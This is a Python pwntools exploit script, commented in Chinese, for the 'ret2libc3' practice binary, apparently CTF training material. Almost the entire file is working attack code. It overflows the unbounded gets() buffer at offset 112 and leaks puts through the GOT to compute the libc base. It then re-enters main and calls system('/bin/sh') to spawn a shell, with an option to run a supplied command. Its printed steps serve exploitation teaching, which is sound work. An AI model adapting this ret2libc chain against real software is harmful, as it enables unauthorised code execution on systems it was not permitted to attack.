#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ret2libc3 
========================
目标: ./ret2libc3   (32 位 ELF, 开启 NX, 无 Canary, 无 PIE)

----
    python3 ret2libc3_exp.py
    python3 ret2libc3_exp.py --cmd "id"
    python3 ret2libc3_exp.py --libc ./libc-2.23.so
"""
import argparse
import sys
from pathlib import Path

from pwn import ELF, context, p32, process, u32

from exp_common import finish, layout, measure_offset, show_checksec, step

context.log_level = "warn"

BIN = "./ret2libc3"
EXPECT_OFFSET = 112
OFFSET_REENTRY = 104              # 第二次进入 main (由 ret 进入) 时的偏移
FAKE_RET = 0xDEADBEEF

LIBC_CANDIDATES = [
    "/lib32/libc.so.6",
    "/lib/i386-linux-gnu/libc.so.6",
    "/lib/libc.so.6",
    "/usr/lib32/libc.so.6",
]


def load_libc(path=None) -> ELF:
    if path:
        return ELF(path, checksec=False)
    for cand in LIBC_CANDIDATES:
        if Path(cand).exists():
            return ELF(cand, checksec=False)
    raise SystemExit("找不到 32 位 libc, 请用 --libc 指定")


def main() -> int:
    parser = argparse.ArgumentParser(description="ret2libc3 exp")
    parser.add_argument("--cmd", help="拿到 shell 后自动执行的命令 (省略则进入交互)")
    parser.add_argument("--libc", help="libc.so.6 路径 (默认自动探测本机 32 位 libc)")
    args = parser.parse_args()

    elf = ELF(BIN, checksec=False)
    libc = load_libc(args.libc)

    step(1, "检查保护机制")
    show_checksec(elf)
    print("-> NX 开启: 不能执行栈上 shellcode")
    print("-> 无 PIE: 程序自己的 PLT/GOT 地址固定, 但 libc 的地址是随机的")

    step(2, "定位漏洞并实测偏移")
    print("main 里 gets(&buf) 没有长度限制:")
    print("  0x08048683  lea  eax, [esp+0x1c]   ; buf")
    print("  0x0804868a  call gets@plt           ; 漏洞点")
    off = measure_offset(BIN) or EXPECT_OFFSET
    if off != EXPECT_OFFSET:
        print(f"! 实测偏移 {off} 与预期 {EXPECT_OFFSET} 不一致")
        return 2

    step(3, "收集利用要素: 二进制里没有 system 和 \"/bin/sh\"")
    puts_plt = elf.plt["puts"]
    puts_got = elf.got["puts"]
    main_addr = elf.symbols["main"]
    print(f"puts@plt = {puts_plt:#x}, puts@got = {puts_got:#x}, main = {main_addr:#x}")
    print(f"libc     = {libc.path}")
    print(f"libc 中 puts  偏移 = {libc.symbols['puts']:#x}")
    print(f"libc 中 system 偏移 = {libc.symbols['system']:#x}")
    print(f"libc 中 \"/bin/sh\" 偏移 = {next(libc.search(b'/bin/sh')):#x}")
    print("-> 先用 puts 泄漏 puts 的真实地址, 算出 libc 基址, 再调 system")

    step(4, "构造第一段 payload: 泄漏 puts 的真实地址")
    payload1 = b"A" * off + p32(puts_plt) + p32(main_addr) + p32(puts_got)
    layout(payload1, off, [
        (0, off, "填充"),
        (off, 4, f"返回地址 = puts@plt = {puts_plt:#x}"),
        (off + 4, 4, f"puts 的返回地址 = main = {main_addr:#x} (再来一次 gets)"),
        (off + 8, 4, f"puts 的参数 = puts@got = {puts_got:#x}"),
    ])

    step(5, "发送第一段, 泄漏 libc 基址")
    p = process(BIN)
    p.recvuntil(b"!?")                # 等第一条提示 "Can you find it !?"
    p.sendline(payload1)
    leak = p.recv(4)
    if len(leak) != 4:
        print(f"! 泄漏失败, 只收到 {leak!r}")
        return 1
    puts_addr = u32(leak)
    libc_base = puts_addr - libc.symbols["puts"]
    print(f"泄漏到的 puts 真实地址 = {puts_addr:#x}")
    print(f"减去 libc 中 puts 的偏移 {libc.symbols['puts']:#x}")
    print(f"-> libc 基地址 = {libc_base:#x}")
    p.recvuntil(b"!?")                # 跳过 GOT 剩余字节, 等第二次提示

    step(6, "构造第二段 payload 并拿 shell")
    system_addr = libc_base + libc.symbols["system"]
    bin_sh = libc_base + next(libc.search(b"/bin/sh"))
    print(f"system    = {system_addr:#x}")
    print(f"\"/bin/sh\" = {bin_sh:#x}")
    payload2 = b"A" * OFFSET_REENTRY + p32(system_addr) + p32(FAKE_RET) + p32(bin_sh)
    layout(payload2, OFFSET_REENTRY, [
        (0, OFFSET_REENTRY, "填充 (第二次进入 main, 偏移 104)"),
        (OFFSET_REENTRY, 4, f"返回地址 = system = {system_addr:#x}"),
        (OFFSET_REENTRY + 4, 4, f"system 的假返回地址 = {FAKE_RET:#x}"),
        (OFFSET_REENTRY + 8, 4, f"system 的参数 = \"/bin/sh\" = {bin_sh:#x}"),
    ])
    p.sendline(payload2)
    return finish(p, args.cmd)


if __name__ == "__main__":
    sys.exit(main())
